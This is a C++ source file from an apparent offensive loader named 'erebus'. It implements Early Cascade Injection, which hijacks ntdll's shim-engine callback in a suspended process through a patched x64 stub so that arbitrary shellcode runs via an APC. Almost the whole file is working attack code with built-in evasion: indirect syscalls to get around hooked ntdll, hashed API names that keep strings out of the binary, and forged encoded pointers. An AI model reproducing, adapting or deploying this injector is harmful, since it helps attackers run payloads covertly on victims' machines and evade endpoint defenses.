#include "../../include/loader.hpp"
#include "../../include/evasion/syscall_backend.hpp"

namespace erebus {
#if CONFIG_INJECTION_TYPE == 3

	// ------------------------------------------------------------------------
	// Early Cascade Injection (Outflank, 2024)
	//
	// Hijacks the Shim Engine callback g_pfnSE_DllLoaded (.mrdata) in the
	// suspended child, enabled via g_ShimsEnabled (.data). On resume,
	// LdrInitializeThunk dispatches the cascade stub through the callback; the
	// stub immediately disables the shim engine (prevents the remaining
	// uninitialized SE_* pointers from firing) and queues an intra-process APC
	// on the initial thread pointing at the payload. NtTestAlert drains the
	// queue at the end of LdrInitializeThunk, after kernel32/kernelbase are
	// fully loaded, so the payload executes without loader-lock restrictions.
	//
	// No cross-process APC queuing and no remote thread - the only remote
	// interactions are alloc/write/protect plus two small pointer writes into
	// sections that are writable while the child is suspended (.mrdata) or for
	// the process lifetime (.data).
	// ------------------------------------------------------------------------

	// Position-independent cascade stub (Cracked5pider/earlycascade-injection).
	// Runtime-patched operand slots:
	//   [16] rdx = payload address
	//   [25] mov ds:[addr], al -> g_ShimsEnabled
	//   [35] r8  = context (NULL)
	//   [49] rax = NtQueueApcThread
	static unsigned char cascade_stub_x64[] = {
		0x48, 0x83, 0xec, 0x38,
		0x33, 0xc0,
		0x45, 0x33, 0xc9,
		0x48, 0x21, 0x44, 0x24, 0x20,
		0x48, 0xba,
		0x88, 0x88, 0x88, 0x88, 0x88, 0x88, 0x88, 0x88,   // [16] mov rdx, payload
		0xa2,                                             // [24] mov ds:[...], al
		0x99, 0x99, 0x99, 0x99, 0x99, 0x99, 0x99, 0x99,   // [25] g_ShimsEnabled
		0x49, 0xb8,
		0x77, 0x77, 0x77, 0x77, 0x77, 0x77, 0x77, 0x77,   // [35] mov r8, context
		0x48, 0x8d, 0x48, 0xfe,                           // lea rcx, [rax-2] (NtCurrentThread)
		0x48, 0xb8,
		0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66,   // [49] mov rax, NtQueueApcThread
		0xff, 0xd0,
		0x33, 0xc0,
		0x48, 0x83, 0xc4, 0x38,
		0xc3
	};
	#define CASCADE_STUB_SIZE sizeof(cascade_stub_x64)
	#define NtCurrentThread() ((HANDLE)(LONG_PTR)-2)

	typedef struct _CASCADE_PATTERN {
		BYTE  data[32];
		UINT8 size;
		UINT8 pc_off; // rip-relative offset from the displacement site
	} CASCADE_PATTERN, * PCASCADE_PATTERN;

	#define CascadeInRange(base, ptr, sec) \
		((ULONG_PTR)(ptr) >= (ULONG_PTR)(base) + (sec)->VirtualAddress && \
		 (ULONG_PTR)(ptr) <  (ULONG_PTR)(base) + (sec)->VirtualAddress + (sec)->Misc.VirtualSize)

	// Encodes a pointer with SharedUserData->Cookie the same way ntdll encodes
	// system pointers internally (MalwareTech, EDR-Preloading). Skipping this
	// makes the shim callback dispatch fault on the forged pointer.
	static PVOID CascadeEncodeSystemPtr(IN PVOID pointer)
	{
		ULONG cookie = *(ULONG*)0x7FFE0330;
		return (PVOID)_rotr64((ULONGLONG)cookie ^ (ULONGLONG)pointer, cookie & 0x3F);
	}

	static BOOL CascadeFindSections(IN HMODULE ntdll, OUT PIMAGE_SECTION_HEADER* text_sec,
		OUT PIMAGE_SECTION_HEADER* mrdata_sec, OUT PIMAGE_SECTION_HEADER* data_sec)
	{
		ULONG_PTR cursor = (ULONG_PTR)ntdll + ((PIMAGE_DOS_HEADER)ntdll)->e_lfanew;
		DWORD section_count = ((PIMAGE_NT_HEADERS)cursor)->FileHeader.NumberOfSections;
		cursor = (ULONG_PTR)&((PIMAGE_NT_HEADERS)cursor)->OptionalHeader + ((PIMAGE_NT_HEADERS)cursor)->FileHeader.SizeOfOptionalHeader;

		for (DWORD s = 0; s < section_count; s++)
		{
			if (strcmp((const char*)((PIMAGE_SECTION_HEADER)cursor)->Name, ".text") == 0)
				*text_sec = (PIMAGE_SECTION_HEADER)cursor;
			else if (strcmp((const char*)((PIMAGE_SECTION_HEADER)cursor)->Name, ".mrdata") == 0)
				*mrdata_sec = (PIMAGE_SECTION_HEADER)cursor;
			else if (strcmp((const char*)((PIMAGE_SECTION_HEADER)cursor)->Name, ".data") == 0)
				*data_sec = (PIMAGE_SECTION_HEADER)cursor;
			cursor += sizeof(IMAGE_SECTION_HEADER);
		}

		return (*text_sec && *mrdata_sec && *data_sec);
	}

	// Primary resolution path (c0rnbread.com/early-cascade-injection, Win11 fix):
	// LdrpLoadShimEngine references BOTH symbols via rip-relative addressing but
	// is not exported. Its .text position shifted between Win10 and Win11, so
	// anchor on the nearest exported function and walk forward over function
	// ends (int3 + ret = C3 CC) into LdrpLoadShimEngine. Only in-function delta
	// is the cmp register on g_ShimsEnabled: r12b (44 38 25, Win10) vs
	// r13b (44 38 2D, Win11) - both accepted.
	static BOOL CascadeResolveViaShimEngine(IN HMODULE ntdll, OUT PVOID* se_dll_loaded, OUT PVOID* shims_enabled)
	{
		PIMAGE_SECTION_HEADER text_sec = NULL;
		PIMAGE_SECTION_HEADER mrdata_sec = NULL;
		PIMAGE_SECTION_HEADER data_sec = NULL;

		if (!CascadeFindSections(ntdll, &text_sec, &mrdata_sec, &data_sec))
			return FALSE;

		struct { ULONG anchorHash; int ret_count; } anchors[] = {
			// Win11: 6 function ends below LdrpLoadShimEngine
			{ H("RtlUnlockMemoryBlockLookaside"), 6 },
			// Win10 fallback: 2 function ends (LdrpInitShimEngine -> LdrpLoadShimEngine)
			{ H("RtlQueryDepthSList"), 2 },
		};

		for (int a = 0; a < sizeof(anchors) / sizeof(anchors[0]); a++)
		{
			// Resolve the anchor through the project's hashed export-table walker
			// so the anchor names never appear as plaintext strings.
			FARPROC anchor = erebus::GetProcAddressC(ntdll, anchors[a].anchorHash);
			if (!anchor)
				continue;

			PBYTE ptr = (PBYTE)anchor;
			int i = 0;
			while (i != anchors[a].ret_count)
			{
				if (*(PWORD)ptr == 0xCCC3)
					i += 1;
				ptr += 1;
			}

			// mov rdi, qword [rel g_pfnSE_DllLoaded] -> 48 8B 3D disp32
			while ((*(PDWORD)ptr & 0xFFFFFF) != 0x3D8B48)
				ptr += 1;

			*se_dll_loaded = ptr + *(PULONG)(ptr + 3) + 7;
			if (!CascadeInRange(ntdll, *se_dll_loaded, mrdata_sec))
				continue; // walked into the wrong function - try next anchor

			// cmp byte [rel g_ShimsEnabled], r12b / r13b
			while ((*(PDWORD)ptr & 0xFFFFFF) != 0x253844 && (*(PDWORD)ptr & 0xFFFFFF) != 0x2D3844)
				ptr += 1;

			*shims_enabled = ptr + *(PULONG)(ptr + 3) + 7;
			if (!CascadeInRange(ntdll, *shims_enabled, data_sec))
				continue;

			return TRUE;
		}

		return FALSE;
	}

	static PVOID CascadeFindPattern(IN BYTE* buffer, IN SIZE_T size, IN const BYTE* pattern, IN SIZE_T pattern_size)
	{
		if (size <= pattern_size)
			return NULL;

		for (SIZE_T i = 0; i <= size - pattern_size; i++)
		{
			if (RtlCompareMemory(buffer + i, pattern, pattern_size) == pattern_size)
				return buffer + i;
		}

		return NULL;
	}

	// Fallback: broad .text scan for the cookie-load + shim dispatch sequence,
	// in case the anchor exports are removed/renamed in a future ntdll build.
	static PVOID CascadeFindSeDllLoadedFallback(IN HMODULE ntdll, OUT PVOID* ref_site)
	{
		PIMAGE_SECTION_HEADER text_sec = NULL;
		PIMAGE_SECTION_HEADER mrdata_sec = NULL;
		PIMAGE_SECTION_HEADER data_sec = NULL;

		if (!CascadeFindSections(ntdll, &text_sec, &mrdata_sec, &data_sec))
			return NULL;

		// mov edx, [SharedUserData!Cookie]; mov eax, edx; mov rdi, [rip+disp32]
		BYTE pattern[] = { 0x8B, 0x14, 0x25, 0x30, 0x03, 0xFE, 0x7F, 0x8B, 0xC2, 0x48, 0x8B, 0x3D };

		ULONG_PTR scan = (ULONG_PTR)ntdll + text_sec->VirtualAddress;
		ULONG_PTR end = scan + text_sec->Misc.VirtualSize;

		while ((scan = (ULONG_PTR)CascadeFindPattern((BYTE*)scan, end - scan, pattern, sizeof(pattern))))
		{
			ULONG_PTR disp = scan + sizeof(pattern);

			// displacement must fit in 3 bytes (high byte zero)
			if (*(BYTE*)(disp + 0x3) == 0x00)
			{
				ULONG_PTR target = *(DWORD*)disp + disp + 4;
				if (CascadeInRange(ntdll, target, mrdata_sec))
				{
					*ref_site = (PVOID)disp;
					return (PVOID)target;
				}
			}
			scan = disp;
		}

		*ref_site = NULL;
		return NULL;
	}

	static PVOID CascadeFindShimsEnabledFallback(IN HMODULE ntdll, IN PVOID ref_site)
	{
		PIMAGE_SECTION_HEADER text_sec = NULL;
		PIMAGE_SECTION_HEADER mrdata_sec = NULL;
		PIMAGE_SECTION_HEADER data_sec = NULL;

		if (!CascadeFindSections(ntdll, &text_sec, &mrdata_sec, &data_sec))
			return NULL;

		CASCADE_PATTERN patterns[] = {
			// mov byte ptr [rip+g_ShimsEnabled], 1
			{ { 0xC6, 0x05 }, 0x02, 0x05 },
			// cmp byte ptr [rip+g_ShimsEnabled], r12b (Win10)
			{ { 0x44, 0x38, 0x25 }, 0x03, 0x04 },
			// cmp byte ptr [rip+g_ShimsEnabled], r13b (Win11)
			{ { 0x44, 0x38, 0x2D }, 0x03, 0x04 },
			{ { 0 }, 0, 0 }, // sentinel
		};

		for (PCASCADE_PATTERN pattern = patterns; pattern->size; pattern++)
		{
			ULONG_PTR hit = (ULONG_PTR)ref_site - 0xFF;
			ULONG_PTR end = (ULONG_PTR)ref_site + 0xFF;

			while ((hit = (ULONG_PTR)CascadeFindPattern((BYTE*)hit, end - hit, pattern->data, pattern->size)))
			{
				ULONG_PTR disp = hit + pattern->size;

				if (*(BYTE*)(disp + 0x3) == 0x00)
				{
					ULONG_PTR target = *(DWORD*)disp + disp + pattern->pc_off;
					if (CascadeInRange(ntdll, target, data_sec))
						return (PVOID)target;
				}
				hit = disp;
			}
		}

		return NULL;
	}

	VOID InjectionEarlyCascade(IN BYTE* shellcode, IN SIZE_T shellcode_size, IN HANDLE hProcess, IN HANDLE hThread)
	{
		LOG_INFO("Injection via. EarlyCascade (shim engine callback + intra-process APC)");

		PVOID se_dll_loaded = NULL;
		PVOID shims_enabled = NULL;
		PVOID ref_site = NULL;
		PVOID remote_base = NULL;
		SIZE_T alloc_size = 0;
		ULONG old_protect = 0;
		SIZE_T bytes_written = 0;
		NTSTATUS status;

		HMODULE ntdll = ImportModule("ntdll.dll");
		if (!ntdll) { LOG_ERROR("Failed to get ntdll.dll"); return; }
		ImportFunction(ntdll, NtQueueApcThread, typeNtQueueApcThread);
		ImportFunction(ntdll, NtResumeThread, typeNtResumeThread);
		ImportFunction(ntdll, NtClose, typeNtClose);

		// Direct NT calls for the remote memory work - resolved through the
		// project's indirect syscall backend with an export-table fallback,
		// so hooked ntdll copies are bypassed where available.
		typeNtAllocateVirtualMemory NtAllocateVirtualMemory =
			(typeNtAllocateVirtualMemory)erebus::evasion::GetSyscallStub(H("NtAllocateVirtualMemory"));
		if (!NtAllocateVirtualMemory)
			NtAllocateVirtualMemory = (typeNtAllocateVirtualMemory)erebus::GetProcAddressC(ntdll, H("NtAllocateVirtualMemory"));

		typeNtWriteVirtualMemory NtWriteVirtualMemory =
			(typeNtWriteVirtualMemory)erebus::evasion::GetSyscallStub(H("NtWriteVirtualMemory"));
		if (!NtWriteVirtualMemory)
			NtWriteVirtualMemory = (typeNtWriteVirtualMemory)erebus::GetProcAddressC(ntdll, H("NtWriteVirtualMemory"));

		typeNtProtectVirtualMemory NtProtectVirtualMemory =
			(typeNtProtectVirtualMemory)erebus::evasion::GetSyscallStub(H("NtProtectVirtualMemory"));
		if (!NtProtectVirtualMemory)
			NtProtectVirtualMemory = (typeNtProtectVirtualMemory)erebus::GetProcAddressC(ntdll, H("NtProtectVirtualMemory"));

		if (!NtAllocateVirtualMemory || !NtWriteVirtualMemory || !NtProtectVirtualMemory)
		{
			LOG_ERROR("Failed to resolve NT memory functions");
			return;
		}

		// Same-boot ntdll shares its base across processes, so resolution
		// against the local copy is valid for the suspended child.
		if (!CascadeResolveViaShimEngine(ntdll, &se_dll_loaded, &shims_enabled))
		{
			if (!(se_dll_loaded = CascadeFindSeDllLoadedFallback(ntdll, &ref_site)))
			{
				LOG_ERROR("Failed to locate g_pfnSE_DllLoaded (unsupported ntdll build?)");
				return;
			}

			if (!(shims_enabled = CascadeFindShimsEnabledFallback(ntdll, ref_site)))
			{
				LOG_ERROR("Failed to locate g_ShimsEnabled (unsupported ntdll build?)");
				return;
			}
		}

		// One allocation: [stub][payload]. RW first, write, then flip to RX -
		// never RWX. The stub must be executable before resume since it is
		// dispatched through the shim callback.
		alloc_size = CASCADE_STUB_SIZE + shellcode_size;
		status = NtAllocateVirtualMemory(hProcess, &remote_base, 0, &alloc_size, (MEM_COMMIT | MEM_RESERVE), PAGE_READWRITE);
		if (!NT_SUCCESS(status))
		{
			LOG_ERROR("Failed to allocate remote memory (NTSTATUS: 0x%08lX)", status);
			return;
		}

		// Patch stub operands. NtQueueApcThread's address is the same in the
		// child (shared ntdll base); the flag address is likewise a ntdll
		// address, valid in the child's address space.
		PVOID payload_addr = (PVOID)((ULONG_PTR)remote_base + CASCADE_STUB_SIZE);
		PVOID null_context = NULL;
		memcpy(&cascade_stub_x64[16], &payload_addr, sizeof(PVOID));
		memcpy(&cascade_stub_x64[25], &shims_enabled, sizeof(PVOID));
		memcpy(&cascade_stub_x64[35], &null_context, sizeof(PVOID));
		memcpy(&cascade_stub_x64[49], &NtQueueApcThread, sizeof(PVOID));

		status = NtWriteVirtualMemory(hProcess, remote_base, cascade_stub_x64, CASCADE_STUB_SIZE, &bytes_written);
		if (!NT_SUCCESS(status))
		{
			LOG_ERROR("Failed to write cascade stub (NTSTATUS: 0x%08lX)", status);
			return;
		}

		status = NtWriteVirtualMemory(hProcess, payload_addr, shellcode, shellcode_size, &bytes_written);
		if (!NT_SUCCESS(status))
		{
			LOG_ERROR("Failed to write payload (NTSTATUS: 0x%08lX)", status);
			return;
		}

		status = NtProtectVirtualMemory(hProcess, &remote_base, &alloc_size, PAGE_EXECUTE_READ, &old_protect);
		if (!NT_SUCCESS(status))
		{
			LOG_ERROR("Failed to flip region to RX (NTSTATUS: 0x%08lX)", status);
			return;
		}

		// g_ShimsEnabled lives in .data (writable for the process lifetime).
		BYTE enable_flag = 1;
		status = NtWriteVirtualMemory(hProcess, shims_enabled, &enable_flag, sizeof(BYTE), &bytes_written);
		if (!NT_SUCCESS(status))
		{
			LOG_ERROR("Failed to enable shim engine (NTSTATUS: 0x%08lX)", status);
			return;
		}

		// g_pfnSE_DllLoaded lives in .mrdata, still writable in suspended
		// state - no protection change needed in the child.
		PVOID encoded = CascadeEncodeSystemPtr(remote_base);
		status = NtWriteVirtualMemory(hProcess, se_dll_loaded, &encoded, sizeof(PVOID), &bytes_written);
		if (!NT_SUCCESS(status))
		{
			LOG_ERROR("Failed to hijack g_pfnSE_DllLoaded (NTSTATUS: 0x%08lX)", status);
			return;
		}

		// Resume: LdrInitializeThunk -> shim callback dispatches the stub ->
		// stub disables shims and queues the intra-process APC -> NtTestAlert
		// drains the queue -> payload executes.
		status = NtResumeThread(hThread, NULL);
		if (!NT_SUCCESS(status))
		{
			LOG_ERROR("Failed to resume thread (NTSTATUS: 0x%08lX)", status);
			return;
		}

		NtClose(hThread);
		NtClose(hProcess);

		LOG_SUCCESS("Shim engine hijacked, payload queued via intra-process APC");
		LOG_SUCCESS("Injection Complete!");

		return;
	}
#endif
} // namespace erebus
